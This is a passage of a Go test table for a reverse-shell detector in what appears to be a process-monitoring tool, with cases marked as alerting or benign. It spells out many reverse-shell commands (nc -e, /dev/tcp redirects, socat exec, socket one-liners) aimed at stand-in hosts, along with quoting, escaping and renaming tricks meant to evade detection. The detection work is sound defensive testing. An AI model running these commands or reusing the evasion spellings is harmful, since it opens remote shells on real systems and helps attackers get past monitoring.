		{name: "nc -e after a heredoc operator in a comment", processes: []Process{{PID: 1, User: "1000", Command: "sh -c # see <<EOF\nnc -e /bin/sh evilhost 4444", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a # inside a word", processes: []Process{{PID: 1, User: "1000", Command: `sh -c echo \ #; nc -e /bin/sh evilhost 4444`, Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a # behind a line continuation", processes: []Process{{PID: 1, User: "1000", Command: "sh -c echo a\\\n#b; nc -e /bin/sh evilhost 4444", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a shift in $[ ]", processes: []Process{{PID: 1, User: "1000", Command: "bash -c echo $[1<<2]\nnc -e /bin/sh evilhost 4444", Name: "bash"}}, wantCount: 1},
		{name: "nc -e after << in a parameter expansion", processes: []Process{{PID: 1, User: "1000", Command: "bash -c echo ${x:-<<E}\nnc -e /bin/sh evilhost 4444", Name: "bash"}}, wantCount: 1},
		{name: "nc -e after a shift in an array subscript", processes: []Process{{PID: 1, User: "1000", Command: "bash -c a[1<<2]=3\nnc -e /bin/sh evilhost 4444", Name: "bash"}}, wantCount: 1},
		{name: "nc -e after a shift in an array literal", processes: []Process{{PID: 1, User: "1000", Command: "bash -c arr=([1<<2]=x)\nnc -e /bin/sh evilhost 4444", Name: "bash"}}, wantCount: 1},
		{name: "nc -e in dash nested subshells", processes: []Process{{PID: 1, User: "1000", Command: "sh -c ((nc -e /bin/sh evilhost 4444))", Name: "sh"}}, wantCount: 1},
		{name: "nc -e in a substitution inside arithmetic", processes: []Process{{PID: 1, User: "1000", Command: "bash -c echo $(( $(nc -e /bin/sh evilhost 4444) + 1 ))", Name: "bash"}}, wantCount: 1},
		{name: "deeply nested shell payloads", processes: []Process{{PID: 1, User: "1000", Command: `sh -c eval eval eval eval eval 'echo bash -i'`, Name: "sh"}}, wantCount: 1},
		{name: "ruby -E in a quoted nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c 'ruby -E UTF-8 s.rb tcp'`, Name: "bash"}}, wantCount: 0},
		{name: "nc -e in a single-quoted nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c 'nc -e /bin/sh evilhost 4444'`, Name: "bash"}}, wantCount: 1},
		{name: "nc -e in a double-quoted nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c "nc -e /bin/sh evilhost 4444"`, Name: "bash"}}, wantCount: 1},
		{name: "nc -e three shells deep", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c "dash -c 'nc -e /bin/sh evilhost 4444'"`, Name: "bash"}}, wantCount: 1},
		{name: "nc -e in an unclosed quoted payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c 'nc -e /bin/sh evilhost 4444`, Name: "bash"}}, wantCount: 1},
		{name: "quoted text in a nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c 'echo "a; nc -e /bin/sh h 4444"'`, Name: "bash"}}, wantCount: 0},
		{name: "quoted positional arg after a nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c sh -c 'echo' 'x; nc -e /bin/sh h 4444'`, Name: "bash"}}, wantCount: 0},
		{name: "nc -e in a busybox nested payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c busybox sh -c 'nc -e /bin/sh h 4444'`, Name: "bash"}}, wantCount: 1},
		{name: "quoted text in a shell's own argv", processes: []Process{{PID: 1, User: "1000", Command: `bash -c echo 'x; nc -e /bin/sh h 4444'`, Name: "bash"}}, wantCount: 0},
		{name: "quoted text in a busybox shell's argv", processes: []Process{{PID: 1, User: "1000", Command: `busybox sh -c echo 'x; nc -e /bin/sh h 4444'`, Name: "busybox"}}, wantCount: 0},
		{
			name: "powershell TCP reverse shell stays detected",
			processes: []Process{
				{PID: 1, User: "1000", Command: `powershell -nop -c $c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)`},
			},
			wantCount: 1,
		},

		// A shell's argv read with its word boundaries: only the word after -c
		// is code; the words after it are the payload's positional arguments
		// ($0, $1, ...), text like any other program's arguments.
		{name: "reverse-shell text in a shell's positional arg", processes: []Process{argvProcess("sh", "sh", "-c", "echo", "x; nc -e /bin/sh h 4444")}, wantCount: 0},
		{name: "interactive shell text in a positional arg", processes: []Process{argvProcess("bash", "bash", "-c", "echo", "bash -i")}, wantCount: 0},
		{name: "socat text in a positional arg", processes: []Process{argvProcess("sh", "sh", "-c", "echo", "socat tcp:1.2.3.4:4444 exec:sh")}, wantCount: 0},
		{name: "empty code word with a reverse shell in the next arg", processes: []Process{argvProcess("sh", "sh", "-c", "", "nc -e /bin/sh h 4444")}, wantCount: 0},
		{name: "busybox shell with reverse-shell text in a positional arg", processes: []Process{argvProcess("busybox", "busybox", "sh", "-c", "echo", "nc -e /bin/sh h 4444")}, wantCount: 0},
		{name: "nohup'd shell with reverse-shell text in a positional arg", processes: []Process{argvProcess("nohup", "nohup", "sh", "-c", "echo", "nc -e /bin/sh h 4444")}, wantCount: 0},
		{name: "reverse-shell text quoted inside the code word", processes: []Process{argvProcess("sh", "sh", "-c", "echo 'nc -e /bin/sh h 4444'")}, wantCount: 0},
		// `sh -c sh -c 'nc ...'` runs the command `sh` with $0=-c: the words
		// after the code are not a nested shell's options.
		{name: "positional args are not a nested shell's options", processes: []Process{argvProcess("sh", "sh", "-c", "sh", "-c", "nc -e /bin/sh h 4444")}, wantCount: 0},
		// The same patterns stay detected when the code is in the -c word.
		{name: "reverse shell in the -c word", processes: []Process{argvProcess("sh", "sh", "-c", "x; nc -e /bin/sh h 4444")}, wantCount: 1},
		{name: "reverse shell in a -lc word", processes: []Process{argvProcess("sh", "sh", "-lc", "x; nc -e /bin/sh h 4444")}, wantCount: 1},
		{name: "reverse shell after -o with a value", processes: []Process{argvProcess("bash", "bash", "-o", "pipefail", "-c", "nc -e /bin/sh evilhost 4444")}, wantCount: 1},
		{name: "reverse shell after an echo in the code word", processes: []Process{argvProcess("sh", "sh", "-c", "echo 'hi'; nc -e /bin/sh h 4444")}, wantCount: 1},
		{name: "bash tcp redirect in the code word", processes: []Process{argvProcess("bash", "bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")}, wantCount: 1},
		{name: "socat in the code word", processes: []Process{argvProcess("sh", "sh", "-c", "socat tcp:10.0.0.1:4444 exec:sh")}, wantCount: 1},
		{name: "python one-liner in the code word", processes: []Process{argvProcess("sh", "sh", "-c", "python3 -c 'import socket;s=socket.socket()'")}, wantCount: 1},
		{name: "perl -MIO in the code word", processes: []Process{argvProcess("sh", "sh", "-c", "perl -MIO::Socket -e 1")}, wantCount: 1},
		{name: "php -r in the code word", processes: []Process{argvProcess("sh", "sh", "-c", `php -r '$s=fsockopen("10.0.0.1",4444);'`)}, wantCount: 1},
		{name: "ruby -rsocket in the code word", processes: []Process{argvProcess("sh", "sh", "-c", "ruby -rsocket -e 1")}, wantCount: 1},
		{name: "pwsh -c with a TCP client", processes: []Process{argvProcess("pwsh", "pwsh", "-c", "$c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)")}, wantCount: 1},
		{name: "busybox shell with a reverse shell in the -c word", processes: []Process{argvProcess("busybox", "busybox", "sh", "-c", "nc -e /bin/sh h 4444")}, wantCount: 1},
		{name: "env-wrapped shell with a reverse shell in the -c word", processes: []Process{argvProcess("env", "env", "A=1", "sh", "-c", "nc -e /bin/sh h 4444")}, wantCount: 1},
		{name: "nested shell -c word", processes: []Process{argvProcess("sh", "sh", "-c", "sh -c 'nc -e /bin/sh h 4444'")}, wantCount: 1},
		{name: "nc -e as argv", processes: []Process{argvProcess("nc", "nc", "-e", "/bin/sh", "h", "4444")}, wantCount: 1},
		{name: "python -c as argv", processes: []Process{argvProcess("python3", "python3", "-c", "import socket;s=socket.socket()")}, wantCount: 1},
		{name: "one-word argv keeps the space-split reading", processes: []Process{argvProcess("sh", "sh -c x; nc -e /bin/sh h 4444")}, wantCount: 1},
		// A spoofed process title (exec -a 'nc -e ...' sleep 30) is matched on
		// purpose: argv[0] is read as words split by spaces.
		{name: "spoofed title reading as nc -e", processes: []Process{argvProcess("sleep", "nc -e /bin/bash 192.168.1.1 4444", "30")}, wantCount: 1},
		{name: "spoofed title reading as a bash redirect", processes: []Process{argvProcess("sleep", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "30")}, wantCount: 1},
		// A spoofed title that is a quoted shell command is read as shell code
		// too: the quotes are bytes of the name the process chose to read as.
		{name: "spoofed title reading as a double-quoted sh -c", processes: []Process{argvProcess("sleep", `sh -c "nc -e /bin/sh 10.0.0.1 4444"`, "30")}, wantCount: 1},
		{name: "spoofed title reading as a single-quoted sh -c", processes: []Process{argvProcess("sleep", `sh -c 'nc -e /bin/sh 10.0.0.1 4444'`, "30")}, wantCount: 1},
		{name: "spoofed title reading as a quoted bash -c python one-liner", processes: []Process{argvProcess("sleep", `bash -c "python3 -c 'import socket;socket.socket().connect((\"10.0.0.1\",4444))'"`, "30")}, wantCount: 1},
		// A command-only process (argv of one word) whose program word carries
		// a quote pair is read as shell code too, so the quotes around the
		// program name do not hide what the line reads as.
		{name: "command line with a quoted program reading as nc -e", processes: []Process{{PID: 1, User: "1000", Command: `"nc" -e /bin/sh 10.0.0.1 4444`}}, wantCount: 1},
		{name: "command line with a split-quote program reading as nc -e", processes: []Process{{PID: 1, User: "1000", Command: `n"c" -e /bin/sh 10.0.0.1 4444`}}, wantCount: 1},
		{name: "command line with a single-quoted program reading as a bash redirect", processes: []Process{{PID: 1, User: "1000", Command: `'bash' -i >& /dev/tcp/10.0.0.1/4444`}}, wantCount: 1},
		{name: "command line with a quoted program reading as an interactive shell", processes: []Process{{PID: 1, User: "1000", Command: `"sh" -i`}}, wantCount: 1},
		{name: "command line with a quoted program reading as a python one-liner", processes: []Process{{PID: 1, User: "1000", Command: `"python3" -c import socket`}}, wantCount: 1},
		// /dev/tcp is a shell builtin: a redirect anywhere on the command line
		// counts, also in a positional argument (see reverseShellAnywhere).
		{name: "/dev/tcp in a positional arg stays flagged", processes: []Process{argvProcess("bash", "bash", "-c", `eval "$1"`, "_", "exec 3<>/dev/tcp/10.0.0.1/4444")}, wantCount: 1},
		// A renamed socat is read from argv words, and an argv word can carry
		// spaces: only a word that is a socat address on its own is one, so
		// text that mentions an address does not make a reverse shell.
		{name: "log text naming a socat address", processes: []Process{argvProcess("logger", "logger", "system: worker started", "listening on tcp:localhost:8080")}, wantCount: 0},
		{name: "log text naming a quoted socat address", processes: []Process{argvProcess("logger", "logger", "system: worker started", `quoted tcp:"10.0.0.1":4444 in config`)}, wantCount: 0},
		// Prose after a comma is not a socat option: socat refuses whitespace in
		// an option name, only a value after = may carry spaces.
		{name: "log text starting with a socat address and prose after a comma", processes: []Process{argvProcess("logger", "logger", "system: db down", "tcp:db.internal:5432, retrying in 5s")}, wantCount: 0},
		{name: "log text naming a socat address and a spaced option name", processes: []Process{argvProcess("logger", "logger", "system: db down", "tcp:db.internal:5432,retrying in 5s")}, wantCount: 0},
		{name: "printf text naming a socat address", processes: []Process{argvProcess("printf", "/usr/bin/printf", "system: %s\n", "db at tcp:db.internal:5432")}, wantCount: 0},
		{name: "notification text starting with a socat address", processes: []Process{argvProcess("notify-send", "notify-send", "System: deploy done", "tcp:api.example.com:443 is up")}, wantCount: 0},
		{name: "multi-line argument starting with a socat address", processes: []Process{argvProcess("notify-send", "notify-send", "System: deploy done", "tcp:api.example.com:443\nup")}, wantCount: 0},
		{name: "json argument naming a socat address", processes: []Process{argvProcess("logger", "logger", "system: worker started", `{"endpoint":"tcp:1.2.3.4:4444"}`)}, wantCount: 0},
		{name: "node args reading as socat addresses", processes: []Process{argvProcess("node", "node", "exec: run", "tcp:a.example:80 x")}, wantCount: 0},
		{name: "rg search text naming a socat address", processes: []Process{argvProcess("rg", "rg", "-n", "EXEC:", "docs/socat tcp:10.0.0.1:4444 notes.md")}, wantCount: 0},
		// A renamed socat keeps matching: the address word and the EXEC: one.
		{name: "renamed socat as argv", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", "exec:sh -i")}, wantCount: 1},
		{name: "renamed socat with the EXEC: address first", processes: []Process{argvProcess("x", "/tmp/x", "exec:sh", "tcp:10.0.0.1:4444")}, wantCount: 1},
		// Real socat strips a matched quote pair anywhere in the host or the
		// port, so a renamed one carrying them is the same reverse shell.
		{name: "renamed socat with a double-quoted host", processes: []Process{argvProcess("x", "/tmp/x", `tcp:"10.0.0.1":4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a single-quoted host and port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:'10.0.0.1':'4444'`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted part inside the host", processes: []Process{argvProcess("x", "/tmp/x", `tcp:127."0.0".1:4455`, "exec:sh")}, wantCount: 1},
		// socat strips a matched quote pair in the address keyword too, so a
		// renamed one writing "tcp":... or "exec":... is the same reverse shell.
		{name: "renamed socat with a quoted net keyword", processes: []Process{argvProcess("x", "/tmp/x", `"tcp":10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted exec keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `"exec":sh`)}, wantCount: 1},
		{name: "renamed socat with both keywords quoted", processes: []Process{argvProcess("x", "/tmp/x", `"tcp":10.0.0.1:4444`, `"exec":sh`)}, wantCount: 1},
		{name: "renamed socat with a quote inside the net keyword", processes: []Process{argvProcess("x", "/tmp/x", `t"cp":10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quote inside the exec keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `e"xec":sh`)}, wantCount: 1},
		{name: "renamed socat with a quoted single-quoted keyword", processes: []Process{argvProcess("x", "/tmp/x", "'udp':1.2.3.4:53", "exec:sh")}, wantCount: 1},
		// A quoted keyword that is not a socat address keyword stays benign.
		{name: "renamed binary with a quoted non-socat keyword", processes: []Process{argvProcess("x", "/tmp/x", `"tcpSocket":10.0.0.1:4444`, "exec:sh")}, wantCount: 0},
		{name: "socat with a quoted net keyword", processes: []Process{{PID: 1, User: "1000", Command: `socat "tcp":10.0.0.1:4444 exec:sh`}}, wantCount: 1},
		{name: "socat with quoted ssl and exec keywords", processes: []Process{{PID: 1, User: "1000", Command: `socat "ssl":host:443 "exec":sh`}}, wantCount: 1},
		// A single quote is stripped as readily as a double one, and a quote in
		// another word — argv0 or an option value — must not hide the address.
		{name: "renamed socat with a single-quoted exec keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", "'exec':sh")}, wantCount: 1},
		{name: "renamed socat with a quote inside a single-quoted exec keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", "e'xec':sh")}, wantCount: 1},
		{name: "renamed socat with both keywords single-quoted", processes: []Process{argvProcess("x", "/tmp/x", "'tcp':10.0.0.1:4444", "e'xec':sh")}, wantCount: 1},
		{name: "renamed socat with a double-quoted net and single-quoted exec keyword", processes: []Process{argvProcess("x", "/tmp/x", `"tcp":10.0.0.1:4444`, "'exec':sh")}, wantCount: 1},
		{name: "renamed socat with a quote in argv0", processes: []Process{argvProcess("x", `/tmp/x"`, "tcp:10.0.0.1:4444", `"exec":sh`)}, wantCount: 1},
		{name: "renamed socat with a quote in argv0 and a single-quoted exec keyword", processes: []Process{argvProcess("x", `/tmp/x'`, "tcp:10.0.0.1:4444", "'exec':sh")}, wantCount: 1},
		{name: "renamed socat with a quote in an option value", processes: []Process{argvProcess("x", "/tmp/x", `-lpa"b`, "tcp:10.0.0.1:4444", `"exec":sh`)}, wantCount: 1},
		{name: "renamed socat with a quote in an option value and a quoted net keyword", processes: []Process{argvProcess("x", "/tmp/x", `-lpa"b`, `"tcp":10.0.0.1:4444`, "system:sh")}, wantCount: 1},
		{name: "renamed socat with a quote in argv0, command line only", processes: []Process{{PID: 1, User: "1000", Command: `/tmp/x" tcp:10.0.0.1:4444 "exec":sh`}}, wantCount: 1},
		{name: "socat with a single-quoted exec keyword", processes: []Process{argvProcess("socat", "socat", "unix-listen:/tmp/s", "'exec':sh")}, wantCount: 1},
		// socat strips a backslash escape in the address keyword too, so a
		// renamed one writing t\cp:... or e\xec:... is the same reverse shell.
		{name: "renamed socat with an escaped net keyword", processes: []Process{argvProcess("x", "/tmp/x", `t\cp:10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped exec keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `e\xec:sh`)}, wantCount: 1},
		{name: "renamed socat with both keywords escaped", processes: []Process{argvProcess("x", "/tmp/x", `t\cp:10.0.0.1:4444`, `e\xec:sh`)}, wantCount: 1},
		{name: "renamed socat with an escaped system keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `s\ystem:sh`)}, wantCount: 1},
		{name: "renamed socat with an escaped udp keyword", processes: []Process{argvProcess("x", "/tmp/x", `u\dp:1.2.3.4:53`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an uppercase-escaped net keyword", processes: []Process{argvProcess("x", "/tmp/x", `\TCP:10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an uppercase-escaped system keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `sys\Tem:sh`)}, wantCount: 1},
		// The line is read lower-cased, so a control-escape spelling socat
		// itself refuses — \t reads as TAB, not T — alerts too: it cannot be
		// told from the working \T form, and a missed reverse shell costs more.
		{name: "renamed socat with a control-escape spelling socat refuses", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444", `sys\tem:sh`)}, wantCount: 1},
		{name: "renamed socat with an escaped keyword and a quote in argv0", processes: []Process{argvProcess("x", `/tmp/x"`, `t\cp:10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped keyword, command line only", processes: []Process{{PID: 1, User: "1000", Command: `x t\cp:10.0.0.1:4444 e\xec:sh`}}, wantCount: 1},
		{name: "socat with escaped net and exec keywords", processes: []Process{{PID: 1, User: "1000", Command: `socat t\cp:attacker:4444 e\xec:sh`}}, wantCount: 1},
		{name: "socat with an exec keyword escaped inside quotes", processes: []Process{argvProcess("socat", "socat", `u\dp:attacker:53`, `'e\xec:sh'`)}, wantCount: 1},
		{name: "renamed socat with an escaped host byte", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.\1:4444`, "exec:sh")}, wantCount: 1},
		// socat strips a backslash escape in the host and the port too, so a
		// renamed one writing tcp:h:\p reaches the same endpoint as the bare
		// form. A trailing backslash escapes the terminating NUL: socat reads
		// on into the next argument or environment string, and a valid option
		// there makes the address connect, so that form must alert too.
		{name: "renamed socat with an escaped port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:127.0.0.1:\4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped byte inside the port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:4\444`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped named port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\http`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped port inside quotes", processes: []Process{argvProcess("x", "/tmp/x", `tcp:127.0.0.1:"\4455"`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a trailing backslash on the port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:4444\`, "exec:sh")}, wantCount: 1},
		// An escaped keyword that is not a socat address keyword stays benign.
		{name: "renamed binary with an escaped non-socat keyword", processes: []Process{argvProcess("x", "/tmp/x", `t\cpSocket:10.0.0.1:4444`, "exec:sh")}, wantCount: 0},
		{name: "log text naming an escaped socat address", processes: []Process{argvProcess("logger", "logger", "system: worker started", `escaped t\cp:10.0.0.1:4444 in config`)}, wantCount: 0},
		// The collector records argv[0] as one word: a reverse shell under a
		// path carrying a space or a newline is the same reverse shell under
		// it, whatever program it is.
		{name: "renamed socat with a space in its path", processes: []Process{argvProcess("my socat", "/tmp/my socat", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a space in its path and no process name", processes: []Process{argvProcess("", "/tmp/my socat", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a space in its path and the EXEC: address first", processes: []Process{argvProcess("my socat", "/tmp/my socat", "exec:sh", "tcp:10.0.0.1:4444")}, wantCount: 1},
		{name: "renamed socat with a space in its path and an escaped keyword", processes: []Process{argvProcess("my socat", "/tmp/my socat", `t\cp:10.0.0.1:4444`, "exec:sh")}, wantCount: 1},
		{name: "socat with a space in its directory", processes: []Process{argvProcess("socat", "/tmp/my socat/socat", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "socat with a space in its directory and no process name", processes: []Process{argvProcess("", "/tmp/my socat/socat", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "nc with a space in its path", processes: []Process{argvProcess("nc", "/tmp/my dir/nc", "-e", "/bin/sh", "10.0.0.1", "4444")}, wantCount: 1},
		{name: "an interactive shell with a space in its path", processes: []Process{argvProcess("bash", "/tmp/my dir/bash", "-i")}, wantCount: 1},
		{name: "a python one-liner with a space in its path", processes: []Process{argvProcess("python3", "/tmp/my dir/python3", "-c", `import socket;socket.socket().connect(("10.0.0.1",4444))`)}, wantCount: 1},
		{name: "a shell payload with a space in the shell path", processes: []Process{argvProcess("sh", "/my dir/sh", "-c", "nc -e /bin/sh 10.0.0.1 4444")}, wantCount: 1},
		{name: "renamed socat with a newline in its path", processes: []Process{argvProcess("x", "/tmp/my\nx", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		// A spaced program word is only the program: text that names socat or
		// an address in another program's arguments stays benign.
		{name: "a spaced program name naming a socat address", processes: []Process{argvProcess("my tool", "/tmp/my tool", "check tcp:10.0.0.1:4444", "status")}, wantCount: 0},
		{name: "a spaced program name with socat text in an argument", processes: []Process{argvProcess("my grep", "/tmp/my grep", "EXEC:", "notes")}, wantCount: 0},
		{name: "a spaced program name running plain options", processes: []Process{argvProcess("my socat", "/tmp/my socat", "--version")}, wantCount: 0},
		{name: "renamed socat with address options", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444,reuseaddr", "exec:sh")}, wantCount: 1},
		// A socat option value may carry spaces; only the address part, up to the
		// first comma, must be one word (socat refuses whitespace in it).
		{name: "renamed socat with an option value carrying a space", processes: []Process{argvProcess("x", "/tmp/x", "exec:sh", "tcp:10.0.0.1:4444,setsockopt-string=1:7:x y")}, wantCount: 1},
		// socat reads a comma nested at \x, in quotes or in a bracket group as
		// part of the option value, so the address is still one argv word.
		{name: "renamed socat with an escaped comma in an option value", processes: []Process{argvProcess("x", "/tmp/x", "exec:sh", `tcp:10.0.0.1:4444,setsockopt-string=1:7:x\, y`)}, wantCount: 1},
		{name: "renamed socat with a quoted comma in an option value", processes: []Process{argvProcess("x", "/tmp/x", "exec:sh", `tcp:10.0.0.1:4444,setsockopt-string=1:7:"x, y"`)}, wantCount: 1},
		{name: "renamed socat with a bracketed comma in an option value", processes: []Process{argvProcess("x", "/tmp/x", "exec:sh", "tcp:10.0.0.1:4444,setsockopt-string=1:7:(x, y)")}, wantCount: 1},
		{name: "renamed socat with a spaced option value and the address first", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4444,setsockopt-string=1:7:x y", "exec:sh")}, wantCount: 1},
		// socat's number parser reads a numeric port past leading whitespace
		// and a single '+' (probed with socat 1.8.1.1): such an address
		// connects, so it alerts like the bare form, escaped or not.
		{name: "renamed socat with a plus port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:+4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a spaced port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1: 4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a spaced plus port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:  +4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\ 4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:" 4455"`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a single-quoted spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:' 4455'`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted plus-spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:" +4455"`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a plus port", processes: []Process{argvProcess("x", "/tmp/x", "tcp-listen:+4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a spaced port", processes: []Process{argvProcess("x", "/tmp/x", "tcp-listen: 4455", "exec:sh")}, wantCount: 1},
		// socat's number parser skips all six C whitespace bytes and reads
		// their `\t`-style escapes before a numeric port (probed with socat
		// 1.8.1.1), raw, escaped or mixed with spaces and quotes.
		{name: "renamed socat with a carriage-return port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\r4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a vertical-tab port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\v4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a form-feed port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\f4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a newline port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\n4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a space carriage-return port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1: \r4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a carriage-return plus port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\r+4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted carriage-return port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:\"\r4455\"", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped tab spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\t 4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a spaced escaped tab port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1: \t4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped escaped-tab port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\ \t4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped carriage-return spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\r 4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped newline plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\n +4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a quoted escaped tab spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:"\t 4455"`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with a split-quoted plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:" ""+4455`, "exec:sh")}, wantCount: 1},
		// A quote pair split by another pair leaves the joined command line
		// cut mid-pair: the scope still reads the address word whole.
		{name: "renamed socat with a split-quoted space and plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1: " ""+"4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an escaped split-quoted space and plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp:10.0.0.1:\ " ""+"4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a split-quoted space and plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp-listen: " ""+"4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a carriage-return port", processes: []Process{argvProcess("x", "/tmp/x", "tcp-listen:\r4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a vertical-tab port", processes: []Process{argvProcess("x", "/tmp/x", "tcp-listen:\v4455", "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with an escaped tab spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp-listen:\t 4455`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a quoted spaced port", processes: []Process{argvProcess("x", "/tmp/x", `tcp-listen:" 4455"`, "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with a single-quoted plus port", processes: []Process{argvProcess("x", "/tmp/x", `tcp-listen:' +4455'`, "exec:sh")}, wantCount: 1},
		// A port socat refuses — a '+' before a service name, whitespace after
		// the digits or inside them — stays benign.
		{name: "renamed binary with a plus service name", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:+http", "exec:sh")}, wantCount: 0},
		{name: "renamed binary with a trailing space in the port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:4455 ", "exec:sh")}, wantCount: 0},
		{name: "renamed binary with a space inside the port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:44 55", "exec:sh")}, wantCount: 0},
		{name: "renamed binary with a plus-space port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:+ 4455", "exec:sh")}, wantCount: 0},
